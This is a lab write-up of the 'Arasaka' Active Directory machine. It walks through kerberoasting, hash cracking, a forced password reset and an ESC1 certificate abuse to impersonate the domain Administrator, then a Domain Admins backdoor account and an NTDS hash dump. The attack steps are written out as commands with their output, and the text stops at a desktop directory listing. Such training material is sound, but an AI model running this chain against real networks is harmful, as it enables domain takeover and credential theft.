---
title: 'Arasaka'
date: '2026-12-06'
excerpt: 'Easy - Windows (Active Directory)'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">Arasaka</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4">Starting Credentials: <code>faraday</code>:<code>hacksmarter123</code>
<br /><br />
<b>Objective and Scope</b><br />
You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, <code>faraday</code>.
<br />
The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.
</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is the root flag?</p>
<p class="mb-3">We begin with a Nmap scan.</p>

```console
user@debian:~/arasaka$ nmap -sC -sV -A 10.0.18.243 -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-06 13:21 +08
Nmap scan report for 10.0.18.243 (10.0.18.243)
Host is up (0.26s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-06 05:22:06Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-06T05:00:13
|_Not valid after:  2027-12-06T05:00:13
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-06T05:00:13
|_Not valid after:  2027-12-06T05:00:13
|_ssl-date: TLS randomness does not represent time
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-06T05:00:13
|_Not valid after:  2027-12-06T05:00:13
|_ssl-date: TLS randomness does not represent time
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-06T05:00:13
|_Not valid after:  2027-12-06T05:00:13
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-06T05:23:29+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Not valid before: 2026-12-05T05:09:31
|_Not valid after:  2027-06-06T05:09:31
| rdp-ntlm-info: 
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-06T05:22:50+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-06T05:22:50
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 105.82 seconds
```

<p class="mb-3">Add the hosts entry.</p>

```console
user@debian:~/arasaka$ echo "10.0.18.243 hacksmarter.local DC01.hacksmarter.local DC01" | sudo tee -a /etc/hosts
[sudo] password for user: 
10.0.18.243 hacksmarter.local DC01.hacksmarter.local DC01
```

<p class="mb-3">We use the provided credentials to obtain bloodhound data to graph the attack vectors.</p>

```console
user@debian:~/arasaka$ bloodhound-python -u 'faraday' -p 'hacksmarter123' -ns 10.0.18.243 -d hacksmarter.local -c all --zip
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: hacksmarter.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 16 users
INFO: Found 52 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.hacksmarter.local
INFO: Done in 00M 50S
INFO: Compressing output into 20261206134418_bloodhound.zip
```

<p class="mb-3">We also need to check for kerberoastable users.</p>

```console
LDAP        10.0.18.243     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never) 
LDAP        10.0.18.243     389    DC01             [+] hacksmarter.local\faraday:hacksmarter123 
LDAP        10.0.18.243     389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.18.243     389    DC01             [*] Total of records returned 1
LDAP        10.0.18.243     389    DC01             [*] sAMAccountName: alt.svc, memberOf: [], pwdLastSet: 2025-09-21 23:07:42.894050, lastLogon: <never>
LDAP        10.0.18.243     389    DC01             $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\alt.svc*$38562b836efaf0cfa543a664d725b2c2$9abe78d28f481ccb51661280cc029c989338ab93f378831fa56b0df00a44ef159a089bd0c44c7d58c3879b7964ee42ddcf4d59fc3e81ffb0037a816933ee789418469914a20a0404350224c1dca4cc742a033ab2efff7c12dc6e587d0aa8e32355f297939b19da46dd48ef8585e0a695977d3d38178e9b668c082429633d44c856bbae57ba4677b86aa35f4b7452dc7ae4b14aee8c52c3482ae756cab8d8e5927ecd51741102fd0fd5a52b53bb88fb6053b1f07bb377c3b1f189b60b7f297ba3b23ff21acebbc5d664fa03c0d60deccb4a46e8ffe699260fe3857146aa0bbfd6f3a60e0479619c65b4683058779e1758632d27768e95d50311473dc5b009f15fdf0a11c6e50332c9bbba1d64fc89832cdd107c337beb1403f6c7cf557f470de2729e9287fc6b1da4f96c202f4090cf3abf4cca9314966ee39ccdd6db3a89d8999d4dd63d660c966122574198eac4322d38db7ce16cf746155b8e2cf8d12d203a971b0d89a94464b3286ba42104515f4d0155858f2bc53b760e4e252aa93630cdd3ac01cb017cc3e276d13d5bb434a2532724fc430163763b3944e1b9dbfbf3f509264f9463f9b01d353876a37dafb3ae4dcbb1c0a1d68d50741eed95e9bfa99481cc735b8abae9dc7c8d98d2cf1699ff401efd57c6d4fcc83a60cdd2c7d2889779bcbf4cd73e30de3b87b3baa7d276ebd4e154ae8ecf0ac1445b352dedd170de4af40449e0bf70b772cf389aef09dc85e724d0ee62fefa705846039c39f37e59d32b4eb3460dbdbf6d17ee3e415a66c118804e85917fd4e0696b5f683046799791aa12e01353e4b1caf3c3d964a99d4d3143b9b66c22e021f921b1ee2199edf9eb229910669c684b20fba18c6d0bcabaee4184a6fef296416180021582172b3b971a1d5fe22688d63e4ee263bdbd71210fe4a00750333f1f4d679caa9228f2e19019a36e008444dc86832fe59e1488622ee2bebb852bf85826a78514a4807501ba23ab8e40cdd5be9acd0f4f024ac4d34caf73d0516aa5e39982930ac79bbd34c2e2ff32f7a3948536873ed550df69766dc2cacb440a21f6a75d4ecf239cbd1820047ba82cfe13aa9c8a43c73800e1cb3cd700524c04bb71caa6670ffce1612e1bb03cabaa3b540236c8f5699ca1743f44b1cc510d8c3316dbb90365ca2a14a4ad5a5fb63d7f1597dbf42d765aeabc792209cc687daeb544915c12534b7c77fa0e4ba68dfb00dfdcdc9d4f366ca0b0dd10449408060af8cd581c4b0be84ba865e53bfd05c197774726800aa36efc9c934ad92f09e6daccbbedcdb5307070f85fa9a19c8dcf623005794abb904c0f836883e61881bb168fd06b8516afc3e851299dba800209fe0662f742b90a18e20e1f47df15c64d339439d93ef770a685885ff85108e5d0eb6a84455984a3e7fb878d67d175110e5cb5687f934cf23f827196734f77b3122a1a5e4e269c5283f2dc3ec79eb77fb7cb6c86476bd8abe4ab90bc5b10e7b51afbad9b0fbdb32fc53ada1eb96087d41dbefb532d1699bb459bc280f978457d7068903b2f
```

<p class="mb-3">Then we bruteforce the hash to obtain the password.</p>

```console
user@debian:~/arasaka$ hashcat -m 13100 kerberoastables.txt /usr/share/wordlists/rockyou.txt
hashcat (v6.2.6) starting

...
[truncated]
...

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344384
* Bytes.....: 139921497
* Keyspace..: 14344384

$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\alt.svc*$38562b836efaf0cfa543a664d725b2c2$9abe78d28f481ccb51661280cc029c989338ab93f378831fa56b0df00a44ef159a089bd0c44c7d58c3879b7964ee42ddcf4d59fc3e81ffb0037a816933ee789418469914a20a0404350224c1dca4cc742a033ab2efff7c12dc6e587d0aa8e32355f297939b19da46dd48ef8585e0a695977d3d38178e9b668c082429633d44c856bbae57ba4677b86aa35f4b7452dc7ae4b14aee8c52c3482ae756cab8d8e5927ecd51741102fd0fd5a52b53bb88fb6053b1f07bb377c3b1f189b60b7f297ba3b23ff21acebbc5d664fa03c0d60deccb4a46e8ffe699260fe3857146aa0bbfd6f3a60e0479619c65b4683058779e1758632d27768e95d50311473dc5b009f15fdf0a11c6e50332c9bbba1d64fc89832cdd107c337beb1403f6c7cf557f470de2729e9287fc6b1da4f96c202f4090cf3abf4cca9314966ee39ccdd6db3a89d8999d4dd63d660c966122574198eac4322d38db7ce16cf746155b8e2cf8d12d203a971b0d89a94464b3286ba42104515f4d0155858f2bc53b760e4e252aa93630cdd3ac01cb017cc3e276d13d5bb434a2532724fc430163763b3944e1b9dbfbf3f509264f9463f9b01d353876a37dafb3ae4dcbb1c0a1d68d50741eed95e9bfa99481cc735b8abae9dc7c8d98d2cf1699ff401efd57c6d4fcc83a60cdd2c7d2889779bcbf4cd73e30de3b87b3baa7d276ebd4e154ae8ecf0ac1445b352dedd170de4af40449e0bf70b772cf389aef09dc85e724d0ee62fefa705846039c39f37e59d32b4eb3460dbdbf6d17ee3e415a66c118804e85917fd4e0696b5f683046799791aa12e01353e4b1caf3c3d964a99d4d3143b9b66c22e021f921b1ee2199edf9eb229910669c684b20fba18c6d0bcabaee4184a6fef296416180021582172b3b971a1d5fe22688d63e4ee263bdbd71210fe4a00750333f1f4d679caa9228f2e19019a36e008444dc86832fe59e1488622ee2bebb852bf85826a78514a4807501ba23ab8e40cdd5be9acd0f4f024ac4d34caf73d0516aa5e39982930ac79bbd34c2e2ff32f7a3948536873ed550df69766dc2cacb440a21f6a75d4ecf239cbd1820047ba82cfe13aa9c8a43c73800e1cb3cd700524c04bb71caa6670ffce1612e1bb03cabaa3b540236c8f5699ca1743f44b1cc510d8c3316dbb90365ca2a14a4ad5a5fb63d7f1597dbf42d765aeabc792209cc687daeb544915c12534b7c77fa0e4ba68dfb00dfdcdc9d4f366ca0b0dd10449408060af8cd581c4b0be84ba865e53bfd05c197774726800aa36efc9c934ad92f09e6daccbbedcdb5307070f85fa9a19c8dcf623005794abb904c0f836883e61881bb168fd06b8516afc3e851299dba800209fe0662f742b90a18e20e1f47df15c64d339439d93ef770a685885ff85108e5d0eb6a84455984a3e7fb878d67d175110e5cb5687f934cf23f827196734f77b3122a1a5e4e269c5283f2dc3ec79eb77fb7cb6c86476bd8abe4ab90bc5b10e7b51afbad9b0fbdb32fc53ada1eb96087d41dbefb532d1699bb459bc280f978457d7068903b2f:babygirl1
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter....903b2f
Time.Started.....: Sun Dec  6 13:50:28 2026 (0 secs)
Time.Estimated...: Sun Dec  6 13:50:28 2026 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   380.3 kH/s (0.42ms) @ Accel:256 Loops:1 Thr:1 Vec:16
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 512/14344384 (0.00%)
Rejected.........: 0/512 (0.00%)
Restore.Point....: 0/14344384 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: 123456 -> letmein
Hardware.Mon.#1..: Util: 58%

Started: Sun Dec  6 13:50:27 2026
Stopped: Sun Dec  6 13:50:30 2026
```

<p class="mb-3">We upload the bloodhound .zip file into BloodHound Web UI in the browser. Just in case we need to obtain the initial password if we setup BloodHound via Docker, we can run <code>docker compose logs bloodhound | grep -i password</code>. Note that the default login username is <code>admin</code>.</p>
<p class="mb-3">In Pathfinding, we use <code>ALT.SVC@HACKSMARTER.LOCAL</code> as the starting point. Then we check the Outbound Object Control and notice it is <code>YORINOBU@HACKSMARTER.LOCAL</code>.</p>

![Arasaka1](/images/arasaka_hacksmarter_image1.png)

<p class="mb-3">This means we can leverage the <code>alt.svc</code> account to takeover <code>yorinobu</code>.</p>

```console
user@debian:~/arasaka$ bloodyad --host DC01.hacksmarter.local -d hacksmarter.local -u alt.svc -p babygirl1 set password Yorinobu 'babygirl1'
[+] Password changed successfully!
```

<p class="mb-3">Back in BloodHound GUI, we then notice that <code>yorinobu</code> has <code>GenericWrite</code> on <code>soulkiller.svc</code>.</p>

![Arasaka2](/images/arasaka_hacksmarter_image2.png)

<p class="mb-3">Now we can leverage a different attack called targeted kerberoasting, by temporarily setting an SPN to obtain the hash and cracking it.</p>

```console
user@debian:~/arasaka$ python3 ~/tools/targetedKerberoast/targetedKerberoast.py -d hacksmarter.local -u yorinobu -p babygirl1 -o tkerberoast
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Writing hash to file for (alt.svc)
[+] Writing hash to file for (Soulkiller.svc)
```

<p class="mb-3">Then we bruteforce the hash using Hashcat.</p>

```console
user@debian:~/arasaka$ hashcat -m 13100 tkerberoast /usr/share/wordlists/rockyou.txt
hashcat (v6.2.6) starting

...
[truncated]
...

$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$c84569edb529fed0772cc9f56ce1a623$0d152f2cfcc29063e43bfbd48316b7c93ab973f0b5fdf407085b8b025f5560ee9d06da54c8cfabd5530574f08892964568cba97bffa65387b2fcdba3c0f307bb5a6beac88a79762c8546db3489779cc6695845ed5d7e6c5ee9f343432a9ef5404236bec6ff8c45e883a36537cf4802d5d584d0eedc9396e86481a50dee3725164613aaa913e938f3d2d4ac8b54ab08270435ebe69eae80a027d17f80504f1ff8b6d1c5f9d267b07c69cff7125d7c28f22edc3abbee51a9c24a6ff85c37e3147b229498bc890a9515740025f1b3548363ed39ee608207bbc0116169d0cb3b5acc5a6dd43dc8de4778dc46f726879759799a5a4965fa47bc857f2140dcc8c4659a5c9a8841d37a408f6ae6236bf7ecfe22a9d08f0299e6196d9120b8cad44f3bec5ef4a7ac8f52eea00ad4be04abd89de36ac3a132d2120c10d505a70fb41cc3bd0c72a82bae6895fbbf58bd079b6b75d14415480f2f78c9e6fc1c7a601ab11feed3675bec388c53348b8d8f641ad2927a8ba49b1eaa19c9f915453bd7429e1a89bb69c64ee5c2bc49f44ca6c69f6352df77d7c18e4879c0e7158dcd1dcc1922ac783b27d2c883b765cdf6df72c899fbfea7a9e953579683341f94870436c6a2b14182b8ee49a81e1558b2928faa52803894ebfa1d259df3367310745d5d991504d80d0e78a43118f22ec7246d77fbbfa3a6e551814c64f8891ab374615ae996f0f6cf7e24f81596d64fe41eaf9758adae82baba5f890b9487b96c0da4db4503f73e60c4d38dec862aa3a02cf43c1bdef8077ef0ee3a5397416e3460f3f91fbc5f0fb3a47f5c5c4c162bacbdba3be1064a773a8f1c0aa7d9e725b36b15e4222b32b2360ba7ca4baf1c9874292dce13b390e2598aae891a4da6c7e625015818e7d98c820f1e7f946d1ca54530048e9914db98653b519cb9038d5199ed67e42bff270a5c37e3012408e0ee1b0fd4d9e2cdca6455f3218e9fc73a1209cada2f610a0ae4c7f3384dff2a4992abfde559679764ac13c37e0632cefd7cae430f63d122814adb2cc5b535b0611c51cb1e4a81fd2343eff2e72183a62d632067028d5fe276755d7ca76355918cb34ebb7f9accdeb2d6b35002d44f340e833257cf066d1f9ad2799257511457cfcbde4c99894ce0bb7f867fe1acf14b230af769c8bc40cbe5847032ab595b41da617e7ea7d776bd3832911ea5e30932e18085015f08596b4d27be123cf81cb8f47242a738d8d36147c0945e06739620a2518a8de1b1ad30c8adba50f609049bcb337344c80d4f39e02cca4bbb12eb7373a776fb2c40556de0be9ae04f1b99bfc31dd2b56338b7474e526b89312c6ad6985273eb66294cd5ef451115196aa574102aa7599285d5fe867cf65af8acd12630fa65b90874ad0a30a1462f45cbc1d4ae12dfdaaa0e0b759b03836cbda81f7f726b3f67ca70c75edfab58705cd2de5acde4918e491a34d53389ffb2fb84bd03a0f6e112b864f4c71881087a9ecb3cbe1552c23ab22cbab6b25902d3ccac8e1898c1dcccb37cf55fa27b02ba46779e07e244f906ba9768b120393c:MYpassword123#
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: tkerberoast
Time.Started.....: Sun Dec  6 14:50:42 2026 (11 secs)
Time.Estimated...: Sun Dec  6 14:50:53 2026 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   911.1 kH/s (0.43ms) @ Accel:256 Loops:1 Thr:1 Vec:16
Recovered........: 2/2 (100.00%) Digests (total), 2/2 (100.00%) Digests (new), 2/2 (100.00%) Salts
Progress.........: 21692416/28688768 (75.61%)
Rejected.........: 0/21692416 (0.00%)
Restore.Point....: 10845696/14344384 (75.61%)
Restore.Sub.#1...: Salt:1 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: MYrockyou07 -> MYSELFALONE
Hardware.Mon.#1..: Util: 87%

Started: Sun Dec  6 14:50:39 2026
Stopped: Sun Dec  6 14:50:54 2026
```

<p class="mb-3">So now we have the user <code>soulkiller.svc@hacksmarter.local</code> with the password <code>MYpassword123#</code>. We use Certipy to query the domain for abusable certificate templates.</p>

```console
user@debian:~/arasaka$ certipy find -u soulkiller.svc@hacksmarter.local -p 'MYpassword123#' -dc-ip 10.0.18.243 -vulnerable -enabled
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'
[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261206145640_Certipy.txt'
[*] Wrote text output to '20261206145640_Certipy.txt'
[*] Saving JSON output to '20261206145640_Certipy.json'
[*] Wrote JSON output to '20261206145640_Certipy.json'
```

<p class="mb-3">Reading the JSON output created by Certipy reveals that an ESC1 vulnerable template is identified.</p>

```JSON
{
  "Certificate Authorities": {
    "0": {
      "CA Name": "hacksmarter-DC01-CA",
      "DNS Name": "DC01.hacksmarter.local",
      "Certificate Subject": "CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local",
      "Certificate Serial Number": "1DBC9F9ECF287FB04FDE66106578611F",
      "Certificate Validity Start": "2025-09-21 15:32:14+00:00",
      "Certificate Validity End": "2030-09-21 15:42:14+00:00",
      "Web Enrollment": {
        "http": {
          "enabled": false
        },
        "https": {
          "enabled": false,
          "channel_binding": null
        }
      },
      "User Specified SAN": "Disabled",
      "Request Disposition": "Issue",
      "Enforce Encryption for Requests": "Enabled",
      "Active Policy": "CertificateAuthority_MicrosoftDefault.Policy",
      "Permissions": {
        "Owner": "HACKSMARTER.LOCAL\\Administrators",
        "Access Rights": {
          "1": [
            "HACKSMARTER.LOCAL\\Administrators",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "2": [
            "HACKSMARTER.LOCAL\\Administrators",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "512": [
            "HACKSMARTER.LOCAL\\Authenticated Users"
          ]
        }
      }
    }
  },
  "Certificate Templates": {
    "0": {
      "Template Name": "AI_Takeover",
      "Display Name": "AI_Takeover",
      "Certificate Authorities": [
        "hacksmarter-DC01-CA"
      ],
      "Enabled": true,
      "Client Authentication": true,
      "Enrollment Agent": false,
      "Any Purpose": false,
      "Enrollee Supplies Subject": true,
      "Certificate Name Flag": [
        1
      ],
      "Enrollment Flag": [
        1,
        8
      ],
      "Private Key Flag": [
        16
      ],
      "Extended Key Usage": [
        "Client Authentication",
        "Secure Email",
        "Encrypting File System"
      ],
      "Requires Manager Approval": false,
      "Requires Key Archival": false,
      "Authorized Signatures Required": 0,
      "Schema Version": 2,
      "Validity Period": "1 year",
      "Renewal Period": "6 weeks",
      "Minimum RSA Key Length": 2048,
      "Template Created": "2025-09-21 16:16:36+00:00",
      "Template Last Modified": "2025-09-21 16:16:36+00:00",
      "Permissions": {
        "Enrollment Permissions": {
          "Enrollment Rights": [
            "HACKSMARTER.LOCAL\\Soulkiller.svc",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ]
        },
        "Object Control Permissions": {
          "Owner": "HACKSMARTER.LOCAL\\Administrator",
          "Full Control Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Owner Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Dacl Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Property Enroll": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ]
        }
      },
      "[+] User Enrollable Principals": [
        "HACKSMARTER.LOCAL\\Soulkiller.svc"
      ],
      "[!] Vulnerabilities": {
        "ESC1": "Enrollee supplies subject and template allows client authentication."
      }
    }
  }
}
```

<p class="mb-3">Now we can request the certificate with the Administrator UPN.</p>

```console
user@debian:~/arasaka$ certipy req -u soulkiller.svc@hacksmarter.local -p 'MYpassword123#' -dc-ip 10.0.18.243 -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn Administrator@hacksmarter.local -sid 'S-1-5-21-3154413470-3340737026-2748725799-500'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

<p class="mb-3">We utilize the certificate for an schannel shell. We will use this to add an account and promote it to domain admins.</p>

```console
user@debian:~/arasaka$ certipy auth -pfx administrator.pfx -dc-ip 10.0.18.243 -ldap-shell
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@hacksmarter.local'
[*]     SAN URL SID: 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*]     Security Extension SID: 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Connecting to 'ldaps://10.0.18.243:636'
[*] Authenticated to '10.0.18.243' as: 'u:HACKSMARTER\\Administrator'
Type help for list of commands

# add_computer hacker$ hacker123
Attempting to add a new computer with the name: hacker$
Inferred Domain DN: DC=hacksmarter,DC=local
Inferred Domain Name: hacksmarter.local
New Computer DN: CN=hacker,CN=Computers,DC=hacksmarter,DC=local
Adding new computer with username: hacker$ and password: hacker123 result: OK

# add_user_to_group hacker$ "Domain Admins"
Adding user: hacker to group Domain Admins result: OK

# exit
Bye!
```

<p class="mb-3">The newly created malicious account is used to dump the <code>NTDS.dit</code> from the domain controller.</p>

```console
SMB         10.0.18.243     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.18.243     445    DC01             [+] hacksmarter.local\hacker$:hacker123 (Pwn3d!)
SMB         10.0.18.243     445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.0.18.243     445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
SMB         10.0.18.243     445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.0.18.243     445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5b5ca92b15454ff09ae4706e59e82509:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Goro:1111:aad3b435b51404eeaad3b435b51404ee:74aa71bbd61e2ac88ef81aec8b2932d8:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\alt.svc:1113:aad3b435b51404eeaad3b435b51404ee:26e86ef5628e57b3a35c38ef272e7081:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Yorinobu:1117:aad3b435b51404eeaad3b435b51404ee:26e86ef5628e57b3a35c38ef272e7081:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Hanako:1125:aad3b435b51404eeaad3b435b51404ee:26e14945d3929d414e802323aae07735:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Faraday:1126:aad3b435b51404eeaad3b435b51404ee:f96db678a7003749059f37636a679da8:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Smasher:1128:aad3b435b51404eeaad3b435b51404ee:97fdd74acb15fa25e00e2c20b8175d36:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Soulkiller.svc:1129:aad3b435b51404eeaad3b435b51404ee:f4ab68f27303bcb4024650d8fc5f973a:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Hellman:1132:aad3b435b51404eeaad3b435b51404ee:c10a625c84b126ac93303c186d7379b9:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\kei.svc:1134:aad3b435b51404eeaad3b435b51404ee:c87f74fac72377f1ca1b32d7d4496fc7:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Silverhand.svc:1144:aad3b435b51404eeaad3b435b51404ee:847fafaf6185ce056a861446259b4b03:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\Oda:1149:aad3b435b51404eeaad3b435b51404ee:47a78a8e02ff7d04b18d40224d2a3993:::
SMB         10.0.18.243     445    DC01             hacksmarter.local\the_emperor:1601:aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133:::
SMB         10.0.18.243     445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:07e93094db2a57a3c1c91648bdfce15e:::
SMB         10.0.18.243     445    DC01             hacker$:3601:aad3b435b51404eeaad3b435b51404ee:bb14b9b9a56c6531d6d90df5fe08f727:::
SMB         10.0.18.243     445    DC01             [+] Dumped 17 NTDS hashes to /home/user/.nxc/logs/ntds/DC01_10.0.18.243_2026-12-06_151617.ntds of which 15 were added to the database
SMB         10.0.18.243     445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         10.0.18.243     445    DC01             [*] grep -iv disabled /home/user/.nxc/logs/ntds/DC01_10.0.18.243_2026-12-06_151617.ntds | cut -d ':' -f1
```

<p class="mb-3">Lastly, we use Evil-WinRM to login as the newly created malicious account, and navigate to the Administrator's Desktop folder to read <code>root.txt</code>.</p>

```console
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\hacker$\Documents> cd C:\Users\Administrator\Ðesktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----         6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
